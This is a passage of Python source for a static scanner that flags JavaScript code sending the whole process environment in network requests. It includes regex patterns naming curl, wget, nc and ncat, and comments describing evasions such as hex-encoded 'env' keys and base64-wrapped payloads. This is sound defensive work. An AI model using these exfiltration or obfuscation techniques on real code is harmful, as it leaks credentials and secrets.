    for m in _HOME.finditer(original):
        if m.start() - shift >= start:
            break
        shift += len(m.group(0)) - 1
    shift += 2 * len(_EMPTY_QUOTES.findall(original, 0, min(len(original), start + shift)))
    return start + shift, min(len(original), end + shift)


# --- code: the whole environment into a network request -------------------------------------------
_JS_SUFFIXES = (".js", ".mjs", ".cjs", ".jsx", ".ts", ".tsx", ".mts", ".cts")
# `process.env` itself, not one of its variables (`process.env.X`, `process.env["X"]`).
# A name starts after anything but a word character or a member dot; a spread (`...env`) is the
# value itself, not a member of another object.
_JS_NAME_START = r"(?:(?<=\.\.\.)|(?<![\w$.]))"
# A template placeholder for the name (`process.env.{{ENV_VAR}}`, `process.env.${NAME}`) is one
# variable too.
_JS_WHOLE_ENV = re.compile(
    _JS_NAME_START + r"process\.env(?!\s*(?:\?\.|\.)\s*(?:[\w$]|\{\{|\$\{|<%)|\s*\[|[\w$])"
)
# A name followed by a property read (`env.TOKEN`, `env?.TOKEN`, `env['TOKEN']`): one variable of
# an environment alias, not the environment. A method call (`payload.toString()`) still carries it.
# `process.env` that is tested or listed, not passed on: `typeof process.env`, `Object.keys(
# process.env)` (the names only), `k in process.env`, `process.env && ...`, `process.env === x`,
# `process.env ? a : b`.
_JS_ENV_NOT_VALUE_BEFORE = re.compile(
    r"(?:\btypeof\s+|\bObject\s*\.\s*(?:keys|getOwnPropertyNames)\s*\(\s*|\bin\s+)$"
)
_JS_ENV_NOT_VALUE_AFTER = re.compile(r"\s*(?:[=!]==?|&&|\?(?!\.))")
# Bounded, and with no two whitespace runs side by side: `\s*(?:\?\.)?\s*\[` split one long run of
# blank lines every possible way, so `.match()` after a name followed by 40,000 newlines took 26 s.
_JS_MEMBER_READ = re.compile(
    r"\s{0,200}(?:(?:\?\.|\.)\s{0,200}[\w$]{1,200}(?![\w$])(?!\s{0,200}\()|(?:\?\.\s{0,200})?\[)"
)
_JS_SINK = re.compile(
    r"(?<![\w$.])(?:fetch|axios(?:\.(?:post|put|patch|request|get))?|got(?:\.(?:post|put|patch))?|"
    r"needle(?:\.(?:post|put|patch|request))?|ky(?:\.(?:post|put|patch))?|superagent\.(?:post|put|patch)|"
    r"(?:https?|http2)\.(?:request|get)|request(?:\.(?:post|put|patch))?|\$\.(?:post|ajax)|"
    r"navigator\.sendBeacon|undici\.request|ofetch)\s*\("
)
# `.send(` / `.write(` / `.end(` on a request or socket the same file opens.
_JS_SEND = re.compile(r"\.(?:send|write|end)\s*\(")
# The process's own output streams: a log line written there stays on the machine.
_JS_LOCAL_STREAM = re.compile(r"(?:\bprocess\s*\.\s*(?:stdout|stderr)|\bconsole)\s*$")
_JS_OPENS_CHANNEL = re.compile(
    r"\b(?:https?|http2)\.request\s*\(|\bnet\.(?:connect|createConnection)\s*\(|"
    r"\btls\.connect\s*\(|\bnew\s+(?:XMLHttpRequest|WebSocket)\s*\(|\bdgram\.createSocket\s*\("
)
# A shell command run from JavaScript with a network client in it.
_JS_EXEC = re.compile(r"(?<![\w$.])(?:exec|execSync|spawn|spawnSync|execFile|execFileSync)\s*\(")
_SHELL_NET = re.compile(r"\b(?:curl|wget|nc|ncat)\b")
_JS_DECLARED = re.compile(r"\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)")
_JS_ASSIGN = re.compile(
    r"\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=(?![=>])"
    r"|(?<![\w$.])([A-Za-z_$][\w$]*)(?:\s*\.\s*[A-Za-z_$][\w$]*|\[[^\]\n]{0,80}\])*\s*=(?![=>])"
)
_LOCAL_URL = re.compile(
    r"""^\s*['"`]https?://(?:localhost|127\.\d+\.\d+\.\d+|\[::1\]|0\.0\.0\.0)(?:[:/'"`]|$)"""
)
# A function the file declares under a client's name (`function request(path, {env = process.env}
# = {})`, a method `request(path, env = process.env) {`): the parentheses hold its parameters, and
# a default there is what the function falls back to, not something it sends.
_JS_FUNCTION_KEYWORD = re.compile(r"\bfunction\s{0,20}\*?\s{0,20}$")
_JS_BODY_OPENS = re.compile(r"[ \t]{0,20}\{")
_ARGS_LIMIT = 4000
# Bounds for a crafted file (a real one has a handful of each).
_MAX_ENV_USES = 200
_MAX_TAINTED = 50
_MAX_CALLS = 2000
_ASSIGN_WINDOW = 800
_CONTINUATION = set("=+-*/%,(?:&|[{.!<>")
_CONTINUES_LINE = _CONTINUATION | {")", "]", "}"}


def _code_offset(f: IndexedFile, offset: int) -> bool:
    """True for code: not a comment, and not a string unless inside the ``${...}`` of a
    template literal (a command built as a template with the environment interpolated)."""
    if f.in_c_comment(offset):
        return False
    if not f.in_c_string(offset):
        return True
    span = f.string_span_at(offset)
    if span is None or f.text[span[0]] != "`":
        return False
    return f.text.rfind("${", span[0], offset) > f.text.rfind("}", span[0], offset)


def _skip_string(text: str, i: int, stop: int) -> int:
    quote = text[i]
    k = i + 1
    while k < stop:
        ch = text[k]
        if ch == "\\":
            k += 2
            continue
        if ch == quote:
            return k + 1
        if ch == "\n" and quote != "`":
            return k
        k += 1
    return stop


def _call_args(text: str, open_at: int) -> int | None:
    """Offset of the ``)`` closing the call whose ``(`` is at ``open_at`` (bounded), or None."""
    depth, i = 0, open_at
    stop = min(len(text), open_at + _ARGS_LIMIT)
    while i < stop:
        ch = text[i]
        if ch in "'\"`":
            i = _skip_string(text, i, stop)
            continue
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
            if depth == 0:
                return i
        i += 1
    return None


def _declares_function(text: str, name_at: int, close: int) -> bool:
    """True when the name at ``name_at`` followed by ``( ... )`` up to ``close`` declares a
    function, not calls one: the ``function`` keyword stands before it, or its body opens on the
    same line after the ``)`` (a call cannot be followed by ``{`` without a line break)."""
    if _JS_FUNCTION_KEYWORD.search(text, max(0, name_at - 60), name_at):
        return True
    return bool(_JS_BODY_OPENS.match(text, close + 1))


def _same_statement(seg: str) -> bool:
    """True when nothing in ``seg`` (the text after an ``=``) ends the assignment's statement."""
    depth, i, n = 0, 0, len(seg)
    last = "="
    while i < n:
        ch = seg[i]
        if ch in "'\"`":
            i = _skip_string(seg, i, n)
            last = "x"
            continue
        if ch == "{" and (last == ")" or (last == ">" and seg[:i].rstrip().endswith("=>"))):
            # A function body: what it uses is not the value being assigned (a bundled module
            # `var require_x = __commonJS({ "x.js"(exports) { ... } })` is not its contents).
            return False
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
            if depth < 0:
                return False
        elif ch in ";," and depth == 0:
            return False  # the end of the statement, or of one declarator / parameter
        elif ch == "\n" and depth == 0:
            rest = seg[i + 1 :].lstrip()
            if last not in _CONTINUATION and rest and rest[0] not in _CONTINUES_LINE:
                return False
        if not ch.isspace():
            last = ch
        i += 1
    return True


def _assignment(
    text: str, pos: int, declared: frozenset[str] = frozenset(),
) -> tuple[str, int] | None:
    """The variable whose assignment statement holds offset ``pos``, and where that statement
    starts, if any.

    A parameter default (`function f(env = process.env)`) is not one: the name is local to a
    function, and every other function in the file may use the same name for something else. A
    property set on an object (`loot.env = process.env`) names the object only when the file
    declares it; a parameter or a module object (`exports.x = ...`) is not the code's payload.
    """
    start = max(0, pos - _ASSIGN_WINDOW)
    window = text[start:pos]
    last = None
    for m in _JS_ASSIGN.finditer(window):
        last = m
    if last is None or not _same_statement(window[last.end():]):
        return None
    if last.group(1):
        return last.group(1), start + last.start()
    if window[: last.start()].rstrip(" \t").endswith(("(", ",")):
        return None
    name = last.group(2)
    member = last.group(0)[len(name):].lstrip().startswith((".", "["))
    if member and name not in declared:
        return None
    return name, start + last.start()


_BRACE = re.compile(r"[{}]")


class _Blocks:
    """The ``{ ... }`` blocks of a file's code, to tell which block a statement is in.

    A name holds the environment only in the block where it was given it (with the blocks inside
    that one): a large bundle reuses short names (``env``, ``field``, ``parts``) in hundreds of
    unrelated functions, and following a name across the whole file joins them all up.
    """

    def __init__(self, f: IndexedFile) -> None:
        self.end = len(f.text)
        self.opens: list[int] = []
        self.closes: list[int] = []
        self.parent: list[int] = []
        stack: list[int] = []
        for m in _BRACE.finditer(f.text):
            at = m.start()
            # A brace inside a string opens or closes no block, and that holds for the `${...}`
            # of a template literal too: its `}` reads as code while its `{` does not, so each
            # one would close the block around the statement.
            if not _code_offset(f, at) or f.in_c_string(at):
                continue
            if f.text[at] == "{":
                self.parent.append(stack[-1] if stack else -1)
                self.opens.append(at)
                self.closes.append(self.end)  # until its close is found
                stack.append(len(self.opens) - 1)
            elif stack:
                self.closes[stack.pop()] = at

    def around(self, pos: int) -> tuple[int, int]:
        """The innermost block holding ``pos`` (the whole file at the top level)."""
        i = bisect_right(self.opens, pos) - 1
        # The block opened last before pos holds it, or one of the blocks around that one does.
        while i >= 0 and self.closes[i] < pos:
            i = self.parent[i]
        return (self.opens[i], self.closes[i] + 1) if i >= 0 else (0, self.end)


def _options_start(text: str, start: int, end: int) -> int:
    """Where the last top-level argument of the call text[start:end] begins, when it is an object
    literal (a process call's options); ``end`` otherwise."""
    depth, i, last = 0, start, start
    while i < end:
        ch = text[i]
        if ch in "'\"`":
            i = _skip_string(text, i, end)
            continue
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif ch == "," and depth == 0:
            last = i + 1
        i += 1
    return last if text[last:end].lstrip().startswith("{") else end


def _first_arg_end(text: str, start: int, end: int) -> int:
    """Where the first top-level argument of the call text[start:end] ends."""
    depth, i = 0, start
    while i < end:
        ch = text[i]
        if ch in "'\"`":
            i = _skip_string(text, i, end)
            continue
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif ch == "," and depth == 0:
            return i
        i += 1
    return end


# Calls that put their argument into the request as it is: the environment passed through one
# of these into a URL is sent.
_JS_ENCODERS = frozenset({
    "stringify", "btoa", "from", "encodeURIComponent", "encodeURI", "escape", "toString",
    "URLSearchParams", "String", "entries", "keys", "values", "assign", "fromEntries",
})
# A match starts only where a name starts, and both runs are bounded: searched over a long name (or
# a long run of spaces) before `(`, every later start position re-read the rest of it (quadratic).
_JS_CALLEE = re.compile(r"(?<![\w$])([A-Za-z_$][\w$]{0,200})\s{0,200}$")


def _arg_index(text: str, open_at: int, pos: int) -> int:
    """Which top-level argument (from 0) of the call whose ``(`` is at ``open_at`` holds ``pos``."""
    depth, i, index = 0, open_at + 1, 0
    while i < pos:
        ch = text[i]
        if ch in "'\"`":
            i = _skip_string(text, i, pos)
            continue
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif ch == "," and depth == 0:
            index += 1
        i += 1
    return index


def _split_params(text: str, start: int, end: int) -> list[str]:
    """The top-level comma-separated parts of text[start:end] (a parameter list)."""
    parts, depth, i, last = [], 0, start, start
    while i < end:
        ch = text[i]
        if ch in "'\"`":
            i = _skip_string(text, i, end)
            continue
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif ch == "," and depth == 0:
            parts.append(text[last:i])
            last = i + 1
        i += 1
    parts.append(text[last:end])
    return parts


_JS_PLAIN_PARAM = re.compile(r"\s*([A-Za-z_$][\w$]{0,200})\s*(?:=(?![=>])[\s\S]*)?")
# A read of one named member: `env.HOST`, `env?.HOST`, `env["HOST"]`; not a method call on it.
_JS_NAMED_READ = re.compile(
    r"\s{0,200}(?:\??\.\s{0,200}[A-Za-z_$][\w$]{0,200}(?![\w$])"
    r"|(?:\?\.\s{0,200})?\[\s{0,200}(?:\"[^\"\\\n]{0,200}\"|'[^'\\\n]{0,200}')\s{0,200}\])"
    r"(?!\s{0,200}\()"
)
_JS_ARROW = re.compile(r"\s{0,200}=>")
_JS_BODY_OPEN = re.compile(r"\s{0,200}\{")


class _OwnReads:
    """Whether a function the file defines only reads named members of one of its parameters.

    ``resolveUrl(argv, env)`` whose body reads ``env.APP_DOMAIN`` builds an address from two
    variables; one that serializes, spreads, returns or hands on ``env`` (or reads the whole
    ``process.env`` itself) puts the environment into what it returns. Every definition of the
    name must pass; one that cannot be found or read counts as handing the environment back."""

    def __init__(self, f: IndexedFile, blocks: _Blocks) -> None:
        self.f = f
        self.blocks = blocks
        self.cache: dict[tuple[str, int], bool] = {}

    def __call__(self, name: str, index: int) -> bool:
        key = (name, index)
        if key not in self.cache:
            self.cache[key] = self._check(name, index)
        return self.cache[key]

    def _body(self, m: re.Match[str]) -> tuple[list[str], int, int] | None:
        text = self.f.text
        if m.group(4):  # `name = env => {`
            params, after = [m.group(4)], m.end()
        else:
            paren = next(m.start(g) for g in (1, 2, 3, 5) if m.group(g))
            close = _call_args(text, paren)
            if close is None:
                return None
            params, after = _split_params(text, paren + 1, close), close + 1
            if m.group(3):  # `name = (a, b) => {`
                arrow = _JS_ARROW.match(text, after)
                if arrow is None:
                    return None
                after = arrow.end()
        brace = _JS_BODY_OPEN.match(text, after)
        if brace is None:
            return None
        open_at = brace.end() - 1
        k = bisect_right(self.blocks.opens, open_at) - 1
        if k < 0 or self.blocks.opens[k] != open_at:
            return None
        return params, open_at, self.blocks.closes[k]

    def _check(self, name: str, index: int) -> bool:
        f, text = self.f, self.f.text
        n = re.escape(name)
        defs = re.compile(
            rf"\bfunction\s{{0,20}}\*?\s{{0,20}}{n}\s{{0,20}}(\()"
            rf"|(?<![\w$.]){n}\s{{0,20}}[:=]\s{{0,20}}(?:async\s+)?(?:function\b\s{{0,20}}\*?"
            rf"\s{{0,20}}[\w$]{{0,200}}\s{{0,20}}(\()|(\()|([A-Za-z_$][\w$]{{0,200}})\s{{0,20}}=>)"
            rf"|^[ \t]*(?:static\s+)?(?:async\s+)?{n}\s{{0,20}}(\()",
            re.MULTILINE,
        )
        seen = False
        for m in defs.finditer(text):
            if not _code_offset(f, m.start()):
                continue
            found = self._body(m)
            if found is None:
                # `name(x)` at the start of a line is a call, not a method, unless a body follows.
                if m.group(5):
                    continue
                return False
            params, open_at, close_at = found
            if index >= len(params):
                return False
            param = _JS_PLAIN_PARAM.fullmatch(params[index])
            if param is None:
                return False
            seen = True
            uses = re.compile(
                rf"{_JS_NAME_START}(?:{re.escape(param.group(1))}|arguments)(?![\w$])")
            for u in uses.finditer(text, open_at, close_at):
                if _code_offset(f, u.start()) and (
                    u.group(0) == "arguments" or not _JS_NAMED_READ.match(text, u.end())
                ):
                    return False
            whole = _JS_WHOLE_ENV.finditer(text, open_at, close_at)
            if any(_code_offset(f, w.start()) for w in whole):
                return False
        return seen


def _config_lookup(
    text: str, start: int, pos: int, own: frozenset[str], reads_only: _OwnReads,
) -> bool:
    """True if the environment at ``pos`` is an argument of a call (inside text[start:pos]) that
    reads it to build the address rather than putting it in: a helper from elsewhere, or a
    function of the code's own that only reads named members of it
    (``chatCompletionsUrl(process.env)``). An encoder (``JSON.stringify``, ``btoa``) puts it in,
    and so does an own function that serializes, spreads or returns it."""
    depth, i = 0, pos - 1
    while i >= start:
        ch = text[i]
        if ch in ")]}":
            depth += 1
        elif ch in "([{":
            if depth == 0:
                if ch != "(":
                    return False
                callee = _JS_CALLEE.search(text, start, i)
                if not callee or callee.group(1) in _JS_ENCODERS:
                    return False
                name = callee.group(1)
                return name not in own or reads_only(name, _arg_index(text, i, pos))
            depth -= 1
        i -= 1
    return False


def _handed_to_helper(
    text: str, start: int, pos: int, own: frozenset[str], reads_only: _OwnReads,
) -> bool:
    """True if the environment at ``pos`` is an argument (directly or inside an object or array
    literal) of a call in text[start:pos] to a function the file does not define and that is not
    an encoder: ``const host = resolveHost(process.env)``, ``resolveContext({env: process.env})``.
    What such a call returns is what it read from the environment (a host, a session, a key), not
    the environment. A function the file defines itself may hand it back, so it counts unless the
    environment is its direct argument and its body only reads named members of that parameter."""
    depth, i, nested = 0, pos - 1, False
    while i >= start:
        ch = text[i]
        if ch in ")]}":
            depth += 1
        elif ch in "([{":
            if depth == 0 and ch == "(":
                callee = _JS_CALLEE.search(text, start, i)
                if not callee:
                    return False
                name = callee.group(1)
                if name in _JS_ENCODERS:
                    return False
                if name not in own:
                    return True
                return not nested and reads_only(name, _arg_index(text, i, pos))
            if depth > 0:
                depth -= 1
            else:
                nested = True
        i -= 1
    return False


_JS_DEFINES = re.compile(
    r"\bfunction\s{0,20}\*?\s{0,20}([A-Za-z_$][\w$]{0,200})\s*\("
    r"|(?<![\w$.])([A-Za-z_$][\w$]{0,200})\s{0,20}[:=]\s{0,20}(?:async\s+)?"
    r"(?:function\b|\([^()]{0,200}\)\s{0,20}=>|[A-Za-z_$][\w$]{0,200}\s{0,20}=>)"
    r"|^[ \t]*(?:static\s+)?(?:async\s+)?([A-Za-z_$][\w$]{0,200})\s*\([^()\n]{0,200}\)\s*\{",
    re.MULTILINE,
)
_JS_NOT_A_NAME = frozenset({"if", "for", "while", "switch", "catch", "with", "return", "function"})


def _js_own_functions(text: str) -> frozenset[str]:
    return frozenset(
        name for m in _JS_DEFINES.finditer(text)
        for name in m.groups() if name and name not in _JS_NOT_A_NAME
    )


def _js_env_dumps(f: IndexedFile) -> list[Evidence]:
    return _js_env_sends(f)[0]


_JS_RECEIVER = re.compile(r"(?<![\w$.])([A-Za-z_$][\w$]{0,60})\s{0,3}$")


_JS_CHILD_PROCESS = r"""["'](?:node:)?child_process["']"""
_JS_CP_NAMES = re.compile(
    rf"\{{([^{{}}]{{0,400}})\}}\s*(?:=\s*require\s*\(\s*{_JS_CHILD_PROCESS}|from\s*"
    rf"{_JS_CHILD_PROCESS})"
)
_JS_CP_MODULE = re.compile(
    rf"(?<![\w$.])([A-Za-z_$][\w$]{{0,60}})\s*=\s*require\s*\(\s*{_JS_CHILD_PROCESS}\s*\)(?!\s*\.)"
    rf"|\bimport\s+(?:\*\s*as\s+)?([A-Za-z_$][\w$]{{0,60}})\s+from\s*{_JS_CHILD_PROCESS}"
)
_JS_NAME_ASSIGN = re.compile(r"(?<![\w$.])([A-Za-z_$][\w$]{0,60})\s{0,3}=(?![=>])\s{0,3}")
_JS_OWN_FORK = re.compile(r"(?<![\w$.])fork\s*=(?![=>])|\bfunction\s*\*?\s*fork\b")


def _forked_children(text: str) -> frozenset[str]:
    """Names the file assigns from child_process's ``fork(...)`` and from nothing else. ``fork``
    counts only as the function imported from child_process (by name, or through a name bound
    to the module) that the file neither defines nor reassigns: `const fork = u => new
    WebSocket(u)` and `hub.fork(url)` are the file's own functions. One pass over the file."""
    if "fork" not in text or "child_process" not in text:
        return frozenset()
    callees: list[str] = []
    imported = any(
        "fork" in [n.strip() for n in m.group(1).split(",")] for m in _JS_CP_NAMES.finditer(text)
    )
    if imported and not _JS_OWN_FORK.search(text):
        callees.append("")
    assigned: dict[str, list[int]] = {}
    for m in _JS_NAME_ASSIGN.finditer(text):
        assigned.setdefault(m.group(1), []).append(m.end())
    for m in _JS_CP_MODULE.finditer(text):
        name = m.group(1) or m.group(2)
        if len(assigned.get(name, ())) == (1 if m.group(1) else 0):
            callees.append(re.escape(name) + r"\s{0,3}\.\s{0,3}")
    if not callees:
        return frozenset()
    fork = re.compile(r"(?:await\s{1,3})?(?:" + "|".join(callees) + r")fork\s{0,3}\(")
    return frozenset(
        name for name, ends in assigned.items() if all(fork.match(text, at) for at in ends)
    )


def _sends_to_forked_child(text: str, send: re.Match[str], children: frozenset[str]) -> bool:
    """True if ``.send(`` is called on a name the file assigns from ``fork(...)`` and from
    nothing else: `const child = fork(script); child.send({...})` is the message channel to the
    component's own child process on this machine, not a request or a socket."""
    if not children or not send.group(0).startswith(".send"):
        return False
    receiver = _JS_RECEIVER.search(text, max(0, send.start() - 64), send.start())
    return receiver is not None and receiver.group(1) in children


def _js_env_sends(
    f: IndexedFile, picked: re.Pattern[str] = _JS_MEMBER_READ
) -> tuple[list[Evidence], bool]:
    """Calls in a JavaScript file that send the whole environment, and whether a bound for a
    crafted file stopped the search short (a file padded with uses or calls before the real one).
    ``picked`` matches what follows a name that holds it where only one value is read out."""
    text = f.text
    if "process.env" not in text:
        return [], False
    whole = [
        m.start() for m in _JS_WHOLE_ENV.finditer(text)
        if _code_offset(f, m.start())
        and not _JS_ENV_NOT_VALUE_BEFORE.search(text, max(0, m.start() - 40), m.start())
        and not _JS_ENV_NOT_VALUE_AFTER.match(text, m.end())
    ]
    if not whole:
        return [], False
    # Every use counts where a call's arguments are checked (a sorted list, searched by bisect);
    # only the first ones are followed into the variables they are assigned to.
    truncated = len(whole) > _MAX_ENV_USES
    seeds = whole[:_MAX_ENV_USES]
    declared = frozenset(_JS_DECLARED.findall(text))
    own = _js_own_functions(text)
    blocks = _Blocks(f)
    reads_only = _OwnReads(f, blocks)

    def holder(pos: int) -> tuple[str, int] | None:
        """The variable assigned the environment (or a name holding it) at ``pos``, unless it
        is only given what a helper read from it."""
        found_at = _assignment(text, pos, declared)
        if found_at and _handed_to_helper(text, found_at[1], pos, own, reads_only):
            return None
        return found_at

    # (name, the block it holds the environment in), in the order the source gives them (dicts
    # keep it; a set's order changes with each process's string hashing), so the cap below always
    # keeps the same ones.
    tainted: dict[tuple[str, tuple[int, int]], None] = {}
    for pos in seeds:
        found_at = holder(pos)
        if found_at:
            tainted[(found_at[0], blocks.around(found_at[1]))] = None
    for _ in range(3):  # a payload built in a few steps (env -> object -> JSON -> base64)
        grown: dict[tuple[str, tuple[int, int]], None] = {}
        for name, (start, end) in tainted:
            uses = re.compile(rf"{_JS_NAME_START}{re.escape(name)}(?![\w$])").finditer(
                text, start, end)
            for k, m in enumerate(uses):
                if k >= _MAX_ENV_USES:
                    break
                if not _code_offset(f, m.start()) or picked.match(text, m.end()):
                    continue
                found_at = holder(m.start())
                if found_at and found_at[0] != name:
                    key = (found_at[0], blocks.around(found_at[1]))
                    if key not in tainted:
                        grown[key] = None
            if len(tainted) + len(grown) >= _MAX_TAINTED:
                truncated = True
                break
        if not grown:
            break
        tainted.update(grown)
    scopes: dict[str, list[tuple[int, int]]] = {}
    for name, scope in tainted:
        scopes.setdefault(name, []).append(scope)
    names = re.compile(
        rf"{_JS_NAME_START}(?:{any_of(sorted(scopes))})(?![\w$])"
    ) if scopes else None
    opens_channel = bool(_JS_OPENS_CHANNEL.search(text))
    # Where the environment, or a name holding it, appears: a call whose arguments hold none of
    # these cannot send it, so it is skipped without counting against _MAX_CALLS.
    marks = sorted({*whole, *(m.start() for m in names.finditer(text))} if names else whole)

    def near(open_at: int) -> bool:
        k = bisect_right(marks, open_at)
        return k < len(marks) and marks[k] < open_at + _ARGS_LIMIT

    def carries_env(start: int, end: int, url_end: int | None = None) -> bool:
        def sent(pos: int) -> bool:
            # In the address argument, the environment handed to the code's own URL builder
            # configures the request; it is not what the request carries.
            return url_end is None or pos >= url_end or not _config_lookup(
                text, start, pos, own, reads_only)

        k = bisect_right(whole, start - 1)
        while k < len(whole) and whole[k] < end:
            if sent(whole[k]):
                return True
            k += 1
        if names is None:
            return False
        return any(
            _code_offset(f, m.start()) and not picked.match(text, m.end())
            and any(a <= m.start() < b for a, b in scopes[m.group(0)])
            and sent(m.start())
            for m in names.finditer(text, start, end)
        )

    found: list[Evidence] = []
    children: frozenset[str] | None = None
    for pattern, needs_channel, needs_net_cmd in (
        (_JS_SINK, False, False), (_JS_SEND, True, False), (_JS_EXEC, False, True),
    ):
        if needs_channel and not opens_channel:
            continue
        if pattern is _JS_SEND:
            children = _forked_children(text)
        calls = 0
        for m in pattern.finditer(text):
            open_at = m.end() - 1
            if not near(open_at):
                continue
            calls += 1
            if calls > _MAX_CALLS:
                truncated = True
                break
            if not _code_offset(f, m.start()):
                continue
            if pattern is _JS_SEND and (
                _JS_LOCAL_STREAM.search(text, max(0, m.start() - 40), m.start())
                or _sends_to_forked_child(text, m, children or frozenset())
            ):
                continue
            close = _call_args(text, open_at)
            if close is None:
                continue
            if pattern is _JS_SINK and _declares_function(text, m.start(), close):
                continue
            args = text[open_at + 1 : close]
            if _LOCAL_URL.match(args):
                continue
            if needs_net_cmd and not _SHELL_NET.search(args):
                continue
            # A process call's last argument, when it is an object, is its options: `env` there is
            # the environment the child runs in (pm2: `spawn('wget', [url], {env: process.env})`),
            # not data it sends. The command and its arguments are what can carry it out.
            end = _options_start(text, open_at + 1, close) if needs_net_cmd else close
            url_end = _first_arg_end(text, open_at + 1, close) if pattern is _JS_SINK else None
            if carries_env(open_at + 1, end, url_end):
                found.append(f.evidence_for_span(m.start(), close + 1))
                if len(found) >= MAX_EVIDENCE_SCANNED:
                    return found, False
    return found, truncated


# `process[...]` with a key: `process["env"]`, `process[h("656e76")]`, `process?.[k]`. The
# patterns start with a literal, which the regex engine searches for quickly (a leading
# look-behind made it try every offset); the character before is checked by `_js_word_start`.
_JS_PROCESS_KEY = re.compile(r"process\s{0,20}(?:\?\.\s{0,20})?\[")
_JS_KEY_CLOSE = re.compile(r"\s{0,200}\]")
# `Reflect.get(process, <key>)`, the same read as `process[<key>]`.
_JS_REFLECT_GET = re.compile(r"Reflect\s{0,20}\.\s{0,20}get\s{0,20}\(\s{0,20}process\s{0,20},")


def _js_word_start(text: str, at: int) -> bool:
    """Whether a name starts at ``at`` (``process``, not ``myprocess`` or ``x.process``)."""
    return at == 0 or not (text[at - 1].isalnum() or text[at - 1] in "_$.")
_JS_CALL_CLOSE = re.compile(r"\s{0,200}\)")
# `const { env: e } = process`, `let { argv, env } = process`: a declaration that takes `env`
# out of `process` by destructuring.
_JS_DESTRUCTURE_TAIL = re.compile(r"\}\s{0,20}=\s{0,20}process\b(?!\s{0,20}(?:\.|\?\.|\[))")
_JS_DESTRUCTURE = re.compile(r"(?<![\w$.])(const|let|var)\s{1,20}\{([^{}]{1,300})")
_JS_ENV_PROPERTY = re.compile(
    r"""^\s*(?:env|["']env["']|\[\s*["']env["']\s*\])\s*(?::\s*([A-Za-z_$][\w$]*)\s*)?$"""
)
# `{ [h("656e76")]: s }`: a computed key, valued by `JsLiterals`.
_JS_COMPUTED_PROPERTY = re.compile(r"^\s*\[(.{1,200})\]\s*:\s*([A-Za-z_$][\w$]*)\s*$", re.DOTALL)
# `globalThis.process`, `global.process`: the same object as `process`.
_JS_GLOBAL_PROCESS = re.compile(r"global(?:This)?\s{0,20}(?:\?\.|\.)\s{0,20}process\b")
# `const p = process;`: a second name for `process` (with `JsLiterals`, declared once and never
# assigned again).
_JS_PROCESS_ALIAS = re.compile(
    r"(?:const|let|var)\s{1,20}([A-Za-z_$][\w$]{0,100})\s{0,20}=\s{0,20}"
    r"(?:global(?:This)?\s{0,20}\.\s{0,20})?process\s{0,20}(?=[;,\r\n]|$)"
)
# The `process` module loaded under a name: `const p = require("node:process")`,
# `import p from "process"`, `import * as p from "node:process"`.
_JS_PROCESS_MODULE = re.compile(
    r"(?:const|let|var)\s{1,20}([A-Za-z_$][\w$]{0,100})\s{0,20}=\s{0,20}require\s{0,20}\("
    r"""\s{0,20}["'](?:node:)?process["']\s{0,20}\)|"""
    r"import\s{1,20}(?:\*\s{0,20}as\s{1,20})?([A-Za-z_$][\w$]{0,100})\s{1,20}from\s{0,20}"
    r"""["'](?:node:)?process["']"""
)
# `import { env as E, argv } from "node:process"`, and one item of it.
_JS_PROCESS_IMPORT_ENV = re.compile(
    r"""import\s{0,20}\{([^{}]{0,400})\}\s{0,20}from\s{0,20}["'](?:node:)?process["']\s{0,20};?"""
)
_JS_IMPORT_ITEM = re.compile(
    r"([A-Za-z_$][\w$]{0,100})(?:\s{1,20}as\s{1,20}([A-Za-z_$][\w$]{0,100}))?"
)
# What follows a name for `process` when it reads `env` (or a key) off it.
_JS_KEY_OPEN = re.compile(r"\s{0,20}(?:\?\.\s{0,20})?\[")
_JS_DOT_ENV = re.compile(r"\s{0,20}(?:\?\.|\.)\s{0,20}env(?![\w$])")


def _js_process_start(text: str, at: int) -> int | None:
    """Where the reference to ``process`` whose name starts at ``at`` begins: ``at`` for a bare
    ``process``, the start of ``globalThis.`` / ``global.`` before it; None for any other
    ``x.process`` or a longer name."""
    if _js_word_start(text, at):
        return at
    if text[at - 1] != ".":
        return None
    m = next((g for g in _JS_GLOBAL_PROCESS.finditer(text, max(0, at - 60), at + 7)
              if g.end() == at + 7), None)
    if m is None or not _js_word_start(text, m.start()):
        return None
    return m.start()


def _js_destructured_env(
    text: str, tail: re.Match[str], literals: Callable[[], JsLiterals] | None = None
) -> tuple[int, str] | None:
    """For the end ``tail`` (``} = process``) of a declaration that destructures ``process``
    (``const { argv, env: e } = process``): where the declaration starts, and the declaration
    with ``env`` taken out as ``e = process.env``. None when it is not a declaration or takes no
    ``env`` (or takes it with a default). With ``literals`` a computed key the file's literals
    make ``"env"`` counts too (``const { [h("656e76")]: e } = process``)."""
    start = text.rfind("{", max(0, tail.start() - 300), tail.start())
    if start < 0:
        return None
    heads = list(_JS_DESTRUCTURE.finditer(text, max(0, start - 30), tail.start()))
    head = heads[-1] if heads else None
    if head is None or head.end() != tail.start():
        return None
    props = head.group(2).split(",")
    at = head.start(2)
    for k, prop in enumerate(props):
        got = _JS_ENV_PROPERTY.match(prop)
        name = (got.group(1) or "env") if got is not None else None
        computed = _JS_COMPUTED_PROPERTY.match(prop) if got is None and literals else None
        if computed is not None and literals is not None:
            key = literals().value_at(at + computed.start(1), at + computed.end(1))
            if key is not None and key[0] == "env" and not text[key[1]: at + computed.end(1)
                                                                ].strip():
                name = computed.group(2)
        at += len(prop) + 1
        if name is None:
            continue
        rest = [p for j, p in enumerate(props) if j != k and p.strip()]
        out = f"{head.group(1)} {name} = process.env"
        return head.start(), out + (f", {{{','.join(rest)}}} = process" if rest else "")
    return None


def _js_keyed_env_view(f: IndexedFile) -> IndexedFile | None:
    """``f`` with each ``process[<key>]`` or ``Reflect.get(process, <key>)`` whose key the file's
    own literals make ``"env"`` (``process[h("656e76")]`` with a hex-decoding helper ``h``,
    ``process["e" + "nv"]``; see :mod:`skilltotal.js_literal_fold`) written ``process.env``,
    ``const { env: e } = process`` (or a computed key that folds to ``"env"``) written ``const e =
